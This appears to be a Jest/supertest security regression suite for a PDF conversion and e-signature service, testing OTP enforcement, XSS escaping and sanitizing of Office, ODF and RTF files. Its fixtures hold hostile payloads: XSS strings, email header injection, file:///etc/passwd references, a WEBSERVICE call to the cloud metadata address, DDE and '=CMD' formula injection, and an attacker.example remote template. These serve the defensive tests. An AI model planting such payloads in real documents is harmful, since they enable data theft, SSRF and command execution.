import request from 'supertest';
import JSZip from 'jszip';
import zlib from 'zlib';
import ExcelJS from 'exceljs';
import { PDFDocument } from 'pdf-lib';
import { PdfToPowerPointOptionsSchema } from '@paperflow/contracts';
import {
  extractPdfSignaturePayload,
  InvalidPkcs12PasswordError,
  parsePkcs12WithWebCrypto
} from '@paperflow/sign-core';
import { createApp } from '../src/app';
import { signEmail, signRepo, signScheduler, signStorage, signWorkflow } from '../src/routes/sign.route';
import { sanitizeArchiveEntryName, dedupeArchiveEntryName } from '../src/utils/filename';
import { safeInflateSync } from '../src/utils/zlib-safe';
import { loadAndValidateSafeZip, sanitizeOdfArchive, sanitizeRelationshipsXml, sanitizeRtfBuffer } from '../src/utils/ooxml-security';
import { BoundedJobStore } from '../src/utils/job-store';
import { normalizeDocx } from '../src/services/word-to-pdf/normalize-docx';
import { normalizeXlsx } from '../src/services/excel-to-pdf/normalize-xlsx';
import { normalizePptx } from '../src/services/powerpoint-to-pdf/normalize-pptx';
import { convertCsvToXlsxBuffer } from '../src/services/excel-to-pdf/csv-handler';
import { applyCoverageGuard } from '../src/services/pdf-to-excel/coverage';
import { sanitizeFormulaInjection } from '../src/services/pdf-to-excel/build';

const SAMPLE_SIG_PNG =
  'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAQAAAAECAYAAACp8Z5+AAAAD0lEQVQImWNgYGD4z0AEYAQABQAB/S4sKAAAAABJRU5ErkJggg==';

async function buildSamplePdf(): Promise<Buffer> {
  const doc = await PDFDocument.create();
  doc.addPage([595, 842]).drawText('Security Verification PDF', { x: 40, y: 760, size: 14 });
  return Buffer.from(await doc.save());
}

describe('Security Hardening Regression Suite', () => {
  const app = createApp();
  const originalSignEnabled = process.env.SIGN_REQUESTS_ENABLED;
  const originalMasterKey = process.env.SIGN_MASTER_KEY;
  const originalOcrEnabled = process.env.OCR_ENABLED;
  const originalPremiumToken = process.env.PREMIUM_OCR_TOKEN;

  beforeEach(() => {
    process.env.SIGN_REQUESTS_ENABLED = 'true';
    process.env.SIGN_MASTER_KEY = '0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef';
    signRepo.clear();
    signStorage.clear();
    signEmail.clear();
    signScheduler.clearAll();
  });

  afterAll(() => {
    process.env.SIGN_REQUESTS_ENABLED = originalSignEnabled;
    process.env.SIGN_MASTER_KEY = originalMasterKey;
    process.env.OCR_ENABLED = originalOcrEnabled;
    process.env.PREMIUM_OCR_TOKEN = originalPremiumToken;
    signScheduler.clearAll();
  });

  it('C-01 & H-02: blocks unauthenticated GDPR export and enforces single-use bound sender OTP tokens', async () => {
    const pdfBuf = await buildSamplePdf();
    const created = await signWorkflow.createAndSendRequest(pdfBuf, 'gdpr.pdf', {
      senderName: 'Alice',
      senderEmail: 'alice-sec@example.com',
      title: 'Confidential Contract',
      signers: [{ id: 's1', name: 'Bob', email: 'bob-sec@example.com', orderIndex: 0 }],
      fields: [{ id: 'f1', pageIndex: 0, type: 'signature', xPt: 50, yPt: 50, widthPt: 120, heightPt: 40, signerId: 's1' }]
    });

    // Unauthenticated email export MUST fail
    const unauth = await request(app)
      .post('/api/v1/sign/gdpr/export')
      .send({ email: 'alice-sec@example.com' });
    expect(unauth.status).toBe(401);
    expect(unauth.body.error.code).toBe('OTP_INVALID');

    // Request-scoped export with valid senderAccessToken succeeds and strips hashes/storage keys
    const scoped = await request(app)
      .post('/api/v1/sign/gdpr/export')
      .set('x-sender-token', created.senderAccessToken)
      .send({ requestId: created.requestId });
    expect(scoped.status).toBe(200);
    expect(scoped.body.data.items).toHaveLength(1);
    expect(scoped.body.data.items[0].senderAccessTokenHash).toBeUndefined();
    expect(scoped.body.data.items[0].originalStorageKey).toBeUndefined();
    expect(scoped.body.data.items[0].signers[0].tokenHash).toBeUndefined();

    // Verify sender OTP returns bound token & consumes after request creation (cannot replay)
    const startOtp = await request(app)
      .post('/api/v1/sign/sender/verify-start')
      .send({ email: 'alice-sec@example.com' });
    const confirmOtp = await request(app)
      .post('/api/v1/sign/sender/verify-confirm')
      .send({ email: 'alice-sec@example.com', code: startOtp.body.data._devOtpCode });
    expect(confirmOtp.status).toBe(200);
    const verificationToken = confirmOtp.body.data.verificationToken;
    expect(typeof verificationToken).toBe('string');

    // Wrong OTP proof rejected even though email was previously verified
    const wrongProof = await request(app)
      .post('/api/v1/sign/requests')
      .set('x-require-sender-otp', 'true')
      .set('x-sender-otp-token', 'forged-token')
      .attach('file', pdfBuf, 'x.pdf')
      .field('payload', JSON.stringify({
        senderName: 'Alice',
        senderEmail: 'alice-sec@example.com',
        title: 'Spoofed',
        signers: [{ id: 's1', name: 'Bob', email: 'bob@example.com', orderIndex: 0 }],
        fields: [{ id: 'f1', pageIndex: 0, type: 'signature', xPt: 20, yPt: 20, widthPt: 100, heightPt: 40, signerId: 's1' }]
      }));
    expect(wrongProof.status).toBe(401);

    // Valid OTP proof succeeds once and is then consumed (replay blocked)
    const validReq = await request(app)
      .post('/api/v1/sign/requests')
      .set('x-require-sender-otp', 'true')
      .set('x-sender-otp-token', verificationToken)
      .attach('file', pdfBuf, 'x.pdf')
      .field('payload', JSON.stringify({
        senderName: 'Alice',
        senderEmail: 'alice-sec@example.com',
        title: 'Verified Req',
        signers: [{ id: 's1', name: 'Bob', email: 'bob@example.com', orderIndex: 0 }],
        fields: [{ id: 'f1', pageIndex: 0, type: 'signature', xPt: 20, yPt: 20, widthPt: 100, heightPt: 40, signerId: 's1' }]
      }));
    expect(validReq.status).toBe(201);

    const replayReq = await request(app)
      .post('/api/v1/sign/requests')
      .set('x-require-sender-otp', 'true')
      .set('x-sender-otp-token', verificationToken)
      .attach('file', pdfBuf, 'x.pdf')
      .field('payload', JSON.stringify({
        senderName: 'Alice',
        senderEmail: 'alice-sec@example.com',
        title: 'Replay Req',
        signers: [{ id: 's1', name: 'Bob', email: 'bob@example.com', orderIndex: 0 }],
        fields: [{ id: 'f1', pageIndex: 0, type: 'signature', xPt: 20, yPt: 20, widthPt: 100, heightPt: 40, signerId: 's1' }]
      }));
    expect(replayReq.status).toBe(401);
  });

  it('H-03, M-01, M-04 & L-02: enforces requireSignerOtp, validates PNG/unassigned fields, escapes decline HTML, handles malformed cookies', async () => {
    const pdfBuf = await buildSamplePdf();
    const created = await signWorkflow.createAndSendRequest(
      pdfBuf,
      'otp-signers.pdf',
      {
        senderName: 'Alice',
        senderEmail: 'alice-otp@example.com',
        title: 'Strict Doc\r\nBcc:evil@x.com <script>alert(1)</script>',
        requireSignerOtp: true,
        order: 'parallel',
        signers: [
          { id: 's1', name: 'Signer <b>One</b>', email: 's1@example.com', orderIndex: 0 },
          { id: 's2', name: 'Signer Two', email: 's2@example.com', orderIndex: 1 }
        ],
        fields: [
          { id: 'f-shared', pageIndex: 0, type: 'signature', xPt: 40, yPt: 40, widthPt: 120, heightPt: 40, required: true },
          { id: 'f2', pageIndex: 0, type: 'signature', xPt: 200, yPt: 40, widthPt: 120, heightPt: 40, signerId: 's2', required: true }
        ]
      },
      {},
      { includeTestLinks: true }
    );

    const tok1 = created._issuedTestLinks!.s1.split('/sign/')[1];
    const tok2 = created._issuedTestLinks!.s2.split('/sign/')[1];

    // Before signer OTP: session hides fields and document/complete return 403 SIGNER_OTP_REQUIRED
    const sessBefore = await request(app).get(`/api/v1/sign/t/${tok1}`);
    expect(sessBefore.status).toBe(200);
    expect(sessBefore.body.data.requiresOtp).toBe(true);
    expect(sessBefore.body.data.otpVerified).toBe(false);
    expect(sessBefore.body.data.assignedFields).toEqual([]);

    const docBefore = await request(app).get(`/api/v1/sign/t/${tok1}/document`);
    expect(docBefore.status).toBe(403);
    expect(docBefore.body.error.code).toBe('SIGNER_OTP_REQUIRED');

    const compBefore = await request(app)
      .post(`/api/v1/sign/t/${tok1}/complete`)
      .send({ consentGiven: true, completedFields: [{ fieldId: 'f-shared', imageDataUrl: SAMPLE_SIG_PNG }] });
    expect(compBefore.status).toBe(403);

    // Start + Verify Signer 1 OTP
    const otpStart1 = await request(app).post(`/api/v1/sign/t/${tok1}/otp/start`);
    expect(otpStart1.status).toBe(200);
    const otpVerify1 = await request(app)
      .post(`/api/v1/sign/t/${tok1}/otp/verify`)
      .send({ code: otpStart1.body.data._devOtpCode });
    expect(otpVerify1.status).toBe(200);
    const signerOtp1 = otpVerify1.body.data.signerOtpToken;

    // Non-PNG signature payload MUST be rejected (prevents multi-signer PDF bricking)
    const badPng = await request(app)
      .post(`/api/v1/sign/t/${tok1}/complete`)
      .set('x-signer-otp-token', signerOtp1)
      .send({
        consentGiven: true,
        completedFields: [{ fieldId: 'f-shared', imageDataUrl: 'data:image/png;base64,bm90LXBuZw==' }]
      });
    expect(badPng.status).toBe(400);

    // Valid PNG completion succeeds
    const ok1 = await request(app)
      .post(`/api/v1/sign/t/${tok1}/complete`)
      .set('x-signer-otp-token', signerOtp1)
      .send({
        consentGiven: true,
        completedFields: [{ fieldId: 'f-shared', imageDataUrl: SAMPLE_SIG_PNG }]
      });
    expect(ok1.status).toBe(200);

    // Verify Signer 2 OTP, then confirm Signer 2 cannot overwrite Signer 1's unassigned field 'f-shared'
    const otpStart2 = await request(app).post(`/api/v1/sign/t/${tok2}/otp/start`);
    const otpVerify2 = await request(app)
      .post(`/api/v1/sign/t/${tok2}/otp/verify`)
      .send({ code: otpStart2.body.data._devOtpCode });
    const signerOtp2 = otpVerify2.body.data.signerOtpToken;

    const overwriteAttempt = await request(app)
      .post(`/api/v1/sign/t/${tok2}/complete`)
      .set('x-signer-otp-token', signerOtp2)
      .send({
        consentGiven: true,
        completedFields: [
          { fieldId: 'f-shared', imageDataUrl: SAMPLE_SIG_PNG },
          { fieldId: 'f2', imageDataUrl: SAMPLE_SIG_PNG }
        ]
      });
    expect(overwriteAttempt.status).toBe(400);

    // Decline with verified signer OTP succeeds, escapes HTML & sanitizes subject
    const dec = await request(app)
      .post(`/api/v1/sign/t/${tok2}/decline`)
      .set('x-signer-otp-token', signerOtp2)
      .send({ reason: '<img src=x onerror=alert(1)>' });
    expect(dec.status).toBe(200);
    const declineMail = signEmail.sent.find((m) => m.to === 'alice-otp@example.com' && m.subject.startsWith('Declined:'));
    expect(declineMail).toBeDefined();
    expect(declineMail!.subject).not.toMatch(/[\r\n]/);
    expect(declineMail!.html).not.toContain('<script>');
    expect(declineMail!.html).not.toContain('<img ');
    expect(declineMail!.html).toContain('&lt;img src=x onerror=alert(1)&gt;');

    // L-02: malformed Cookie header must not throw 500
    const badCookieRes = await request(app)
      .post('/api/v1/sign/sender/verify-start')
      .set('Cookie', 'bad=%ZZ; other=1')
      .send({ email: 'cookie@example.com' });
    expect(badCookieRes.status).toBe(200);
  });

  it('H-01 & C-03: rejects forged premium OCR tokens and traversal/unknown ocrLanguage', async () => {
    process.env.OCR_ENABLED = 'false';
    process.env.PREMIUM_OCR_TOKEN = 'super-secret-ocr-token-123456';

    const pdfBuf = await buildSamplePdf();

    const forgedRes = await request(app)
      .post('/api/v1/pdf-to-excel/convert')
      .set('x-premium-token', 'any-dummy-string')
      .field('mode', 'ocr')
      .attach('files', pdfBuf, 'doc.pdf');
    expect(forgedRes.status).toBe(403);
    expect(forgedRes.body.error.code).toBe('PREMIUM_REQUIRED');

    const bearerForgedRes = await request(app)
      .post('/api/v1/pdf-to-powerpoint/convert')
      .set('Authorization', 'Bearer dummy')
      .field('mode', 'ocr')
      .attach('files', pdfBuf, 'deck.pdf');
    expect(bearerForgedRes.status).toBe(403);

    expect(() => PdfToPowerPointOptionsSchema.parse({ mode: 'ocr', ocrLanguage: '../../evil' })).toThrow();
    expect(PdfToPowerPointOptionsSchema.parse({ mode: 'ocr', ocrLanguage: 'eng' }).ocrLanguage).toBe('eng');
  });

  it('C-02, H-06, L-01 & L-04: sanitizes single-quoted OOXML/formulas/Word fields/archive names and bounds decompression', async () => {
    // L-01 ZipSlip filename sanitizer
    expect(sanitizeArchiveEntryName('../../../etc/passwd.docx', 'pdf')).toBe('passwd.pdf');
    expect(sanitizeArchiveEntryName('..\\..\\evil.pdf', 'docx')).toBe('evil.docx');

    // H-06 bounded zlib inflation
    const hugeZeros = Buffer.alloc(128 * 1024, 0);
    const compressed = zlib.deflateSync(hugeZeros);
    expect(() => safeInflateSync(compressed, 16 * 1024)).toThrow();

    // C-02 Word normalizer strips single/double quoted External rels & INCLUDETEXT
    const docxZip = new JSZip();
    docxZip.file(
      '[Content_Types].xml',
      '<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"></Types>'
    );
    docxZip.file(
      'word/_rels/document.xml.rels',
      "<?xml version='1.0'?><Relationships xmlns='http://schemas.openxmlformats.org/package/2006/relationships'><Relationship Id='r1' Type='http://schemas.openxmlformats.org/officeDocument/2006/relationships/image' Target='file:///etc/passwd' TargetMode='External'/></Relationships>"
    );
    docxZip.file(
      'word/document.xml',
      '<w:document><w:body><w:p><w:r><w:instrText> INCLUDETEXT "file:///etc/passwd" </w:instrText></w:r></w:p></w:body></w:document>'
    );
    const normDocx = await normalizeDocx(await docxZip.generateAsync({ type: 'nodebuffer' }), 'evil.docx');
    const cleanDocxZip = await JSZip.loadAsync(normDocx.buffer);
    expect(await cleanDocxZip.file('word/_rels/document.xml.rels')!.async('text')).not.toContain('file:///etc/passwd');
    expect(await cleanDocxZip.file('word/document.xml')!.async('text')).not.toContain('INCLUDETEXT');

    // C-02 Excel normalizer strips single-quoted External rels & spaced WEBSERVICE formula on ./worksheets/ target
    const xlsxZip = new JSZip();
    xlsxZip.file('[Content_Types].xml', '<Types/>');
    xlsxZip.file('xl/workbook.xml', "<workbook><sheets><sheet name='S1' sheetId='1' r:id='rId1'/></sheets></workbook>");
    xlsxZip.file(
      'xl/_rels/workbook.xml.rels',
      "<Relationships><Relationship Id='rId1' Type='http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet' Target='./worksheets/sheet1.xml'/><Relationship Id='rId2' Type='http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink' Target='file:///etc/shadow' TargetMode='External'/></Relationships>"
    );
    xlsxZip.file(
      'xl/worksheets/sheet1.xml',
      "<worksheet><sheetData><row r='1'><c r='A1' t='str'><f>WEBSERVICE (\"http://169.254.169.254/\")</f><v>ok</v></c></row></sheetData></worksheet>"
    );
    const normXlsx = await normalizeXlsx(await xlsxZip.generateAsync({ type: 'nodebuffer' }));
    const cleanXlsxZip = await JSZip.loadAsync(normXlsx.buffer);
    expect(await cleanXlsxZip.file('xl/_rels/workbook.xml.rels')!.async('text')).not.toContain('file:///etc/shadow');
    expect(await cleanXlsxZip.file('xl/worksheets/sheet1.xml')!.async('text')).not.toContain('WEBSERVICE');

    // C-02 PPTX normalizer strips single-quoted action='file:...'
    const pptxZip = new JSZip();
    pptxZip.file('ppt/presentation.xml', '<p:presentation><p:sldIdLst><p:sldId id="256" r:id="rId1"/></p:sldIdLst></p:presentation>');
    pptxZip.file('ppt/_rels/presentation.xml.rels', '<Relationships><Relationship Id="rId1" Type="slide" Target="slides/slide1.xml"/></Relationships>');
    pptxZip.file('ppt/slides/slide1.xml', "<p:sld><a:hlinkClick action='file:///etc/passwd'/></p:sld>");
    const normPptx = await normalizePptx(await pptxZip.generateAsync({ type: 'nodebuffer' }));
    const cleanPptxZip = await JSZip.loadAsync(normPptx.buffer);
    expect(await cleanPptxZip.file('ppt/slides/slide1.xml')!.async('text')).not.toContain('file:///etc/passwd');

    // H-06 ZIP bomb real uncompressed limit
    const bombZip = new JSZip();
    bombZip.file('big.txt', Buffer.alloc(64 * 1024, 65));
    const bombBuf = await bombZip.generateAsync({ type: 'nodebuffer', compression: 'DEFLATE' });
    await expect(
      loadAndValidateSafeZip(bombBuf, 'bomb.zip', { maxUncompressedBytes: 16 * 1024 })
    ).rejects.toMatchObject({ statusCode: 413, code: 'FILE_TOO_COMPLEX' });

    // L-04 Coverage Text sheet formula injection prefix
    const wb = new ExcelJS.Workbook();
    wb.addWorksheet('Sheet1').addRow(['Header']);
    const covWarnings: string[] = [];
    await applyCoverageGuard(
      wb,
      [{ page: 1, text: "=CMD|' /C calc'!A0\nNormalRecoveredLine" }],
      covWarnings
    );
    const textSheet = wb.getWorksheet('Text')!;
    const vals: string[] = [];
    textSheet.eachRow((r) => vals.push(String(r.getCell(1).value || '')));
    expect(vals.some((v) => v.startsWith("'=CMD"))).toBe(true);
  });

  it('M-05: rejects malformed ASN.1 depth/bounds in parsePkcs12WithWebCrypto and invalid /ByteRange in extractPdfSignaturePayload', async () => {
    // Deeply nested SEQUENCE exceeding MAX_ASN1_DEPTH (32)
    let nested = Buffer.from([0x04, 0x01, 0x41]);
    for (let i = 0; i < 40; i++) {
      nested = Buffer.concat([Buffer.from([0x30, nested.length]), nested]);
    }
    await expect(parsePkcs12WithWebCrypto(new Uint8Array(nested), 'pw')).rejects.toThrow(InvalidPkcs12PasswordError);

    // Out-of-bounds /ByteRange should throw safely instead of slicing wrong offsets
    const fakeSignedPdf = Buffer.from('%PDF-1.4\n/ByteRange [0 999999999 1000000000 50]\n<AABB>\n%%EOF', 'latin1');
    expect(() => extractPdfSignaturePayload(new Uint8Array(fakeSignedPdf))).toThrow();
  });

  it('Re-Audit Domain A: preserves sender OTP lockout, blocks code reuse, enforces requireSignerOtp on /decline, and disables query token fallback', async () => {
    const emailLock = 'lock-bypass@example.com';
    await request(app).post('/api/v1/sign/sender/verify-start').send({ email: emailLock });
    for (let i = 0; i < 5; i++) {
      await request(app).post('/api/v1/sign/sender/verify-confirm').send({ email: emailLock, code: '000000' });
    }
    // Calling verify-start while locked must NOT reset lockedUntil
    const restartWhileLocked = await request(app).post('/api/v1/sign/sender/verify-start').send({ email: emailLock });
    expect(restartWhileLocked.status).toBe(429);
    expect(restartWhileLocked.body.error.code).toBe('OTP_LOCKED');

    // Verified OTP 6-digit code cannot be reused twice
    const s1 = await request(app).post('/api/v1/sign/sender/verify-start').send({ email: 'single-code@example.com' });
    const c1 = await request(app).post('/api/v1/sign/sender/verify-confirm').send({
      email: 'single-code@example.com',
      code: s1.body.data._devOtpCode
    });
    expect(c1.status).toBe(200);
    const c2 = await request(app).post('/api/v1/sign/sender/verify-confirm').send({
      email: 'single-code@example.com',
      code: s1.body.data._devOtpCode
    });
    expect(c2.status).toBe(401);

    // /decline enforces requireSignerOtp when enabled, and query ?senderToken= is rejected
    const pdfBuf = await buildSamplePdf();
    const created = await signWorkflow.createAndSendRequest(
      pdfBuf,
      'decline-otp.pdf',
      {
        senderName: 'Alice',
        senderEmail: 'alice-decl@example.com',
        title: 'Strict Decline',
        requireSignerOtp: true,
        signers: [{ id: 's1', name: 'Signer One', email: 's1d@example.com', orderIndex: 0 }],
        fields: [{ id: 'f1', pageIndex: 0, type: 'signature', xPt: 40, yPt: 40, widthPt: 120, heightPt: 40, signerId: 's1', required: true }]
      },
      {},
      { includeTestLinks: true }
    );
    const tok1 = created._issuedTestLinks!.s1.split('/sign/')[1];
    const declineWithoutOtp = await request(app)
      .post(`/api/v1/sign/t/${tok1}/decline`)
      .send({ reason: 'Unauthenticated cancel attempt' });
    expect(declineWithoutOtp.status).toBe(403);
    expect(declineWithoutOtp.body.error.code).toBe('SIGNER_OTP_REQUIRED');

    const queryTokenReject = await request(app)
      .get(`/api/v1/sign/requests/${created.requestId}?senderToken=${created.senderAccessToken}`);
    expect(queryTokenReject.status).toBe(404);
  });

  it('Re-Audit Domain B: closes XML/ODF/RTF/formula/zip-dedupe/job-store/route parity bypasses', async () => {
    const warnings: string[] = [];

    // attachedTemplate with HTTPS must be stripped before https allowlist returns true
    const rels = sanitizeRelationshipsXml(
      '<Relationships><Relationship Id="r1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="https://attacker.example/t.dotm" TargetMode="External"/><Relationship Id="r2" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="https://safe.example/doc" TargetMode="External"/></Relationships>',
      warnings
    );
    expect(rels.xml).not.toContain('attacker.example');
    expect(rels.xml).toContain('safe.example');

    // Split <w:instrText> runs across elements caught in normalizeDocx
    const splitDocx = new JSZip();
    splitDocx.file('[Content_Types].xml', '<Types/>');
    splitDocx.file(
      'word/document.xml',
      '<w:document><w:body><w:p><w:r><w:instrText>INCLUDE</w:instrText></w:r><w:r><w:instrText>PICTURE "https://attacker.example/x"</w:instrText></w:r></w:p></w:body></w:document>'
    );
    const cleanSplitDocx = await normalizeDocx(await splitDocx.generateAsync({ type: 'nodebuffer' }), 'split.docx');
    expect(await (await JSZip.loadAsync(cleanSplitDocx.buffer)).file('word/document.xml')!.async('text')).not.toContain('attacker.example');

    // Calc native DDE(), wrapped external ref, and definedName formulas caught in normalizeXlsx
    const xZip = new JSZip();
    xZip.file('[Content_Types].xml', '<Types/>');
    xZip.file('xl/workbook.xml', "<workbook><definedNames><definedName name='Evil'>=WEBSERVICE(\"http://169.254.169.254/\")</definedName></definedNames><sheets><sheet name='S1' sheetId='1' r:id='rId1'/></sheets></workbook>");
    xZip.file('xl/_rels/workbook.xml.rels', "<Relationships><Relationship Id='rId1' Type='worksheet' Target='./worksheets/sheet1.xml'/></Relationships>");
    xZip.file('xl/worksheets/sheet1.xml', "<worksheet><sheetData><row r='1'><c r='A1'><f>DDE(\"soffice\",\"x\",\"y\")</f><v>1</v></c><c r='B1'><f>=1+'[http://evil/a.xlsx]S'!A1</f><v>2</v></c></row></sheetData></worksheet>");
    const cleanXlsx = await normalizeXlsx(await xZip.generateAsync({ type: 'nodebuffer' }));
    const reloadedXlsx = await JSZip.loadAsync(cleanXlsx.buffer);
    expect(await reloadedXlsx.file('xl/workbook.xml')!.async('text')).not.toContain('WEBSERVICE');
    const s1Xml = await reloadedXlsx.file('xl/worksheets/sheet1.xml')!.async('text');
    expect(s1Xml).not.toContain('DDE');
    expect(s1Xml).not.toContain('http://evil');

    // ODF & nested RTF sanitization
    const odfZip = new JSZip();
    odfZip.file('content.xml', '<office:document-content><text:dde-connection-decl office:name="x"/><draw:image xl:href="file:///etc/passwd"/></office:document-content>');
    const cleanOdf = await sanitizeOdfArchive(await odfZip.generateAsync({ type: 'nodebuffer' }), 'doc.ods', warnings);
    const odfText = await (await JSZip.loadAsync(cleanOdf)).file('content.xml')!.async('text');
    expect(odfText).not.toContain('dde-connection');
    expect(odfText).not.toContain('/etc/passwd');

    const cleanRtf = sanitizeRtfBuffer(Buffer.from('{\\rtf1{\\*\\objdata {nested 0011} outer}\\field{\\*\\fldinst INCLUDETEXT "file:///etc/passwd"}}', 'latin1'), warnings).toString('latin1');
    expect(cleanRtf).not.toContain('objdata');
    expect(cleanRtf).not.toContain('INCLUDETEXT');

    // Formula injection with leading space/newline & CSV bracket sheet name
    expect(sanitizeFormulaInjection(' =1+1')).toBe("' =1+1");
    expect(sanitizeFormulaInjection('\n=CMD|x')).toBe("'\n=CMD|x");
    const csvRes = await convertCsvToXlsxBuffer(Buffer.from('col1,col2\n =1+1,ok\n'), 'report[1].csv');
    expect(csvRes.xlsxBuffer.subarray(0, 2).toString('ascii')).toBe('PK');

    // Filename dedupe + BoundedJobStore eviction
    const used = new Set<string>();
    expect(dedupeArchiveEntryName('doc.pdf', used, 'pdf')).toBe('doc.pdf');
    expect(dedupeArchiveEntryName('dir/doc.pdf', used, 'pdf')).toBe('doc_2.pdf');

    const bounded = new BoundedJobStore<{ id: string; expiresAt: number }>(2, 100);
    bounded.set('j1', { id: 'j1', expiresAt: Date.now() + 60000 }, 60);
    bounded.set('j2', { id: 'j2', expiresAt: Date.now() + 60000 }, 60);
    expect(bounded.has('j1')).toBe(false);
    expect(bounded.has('j2')).toBe(true);
  });
});
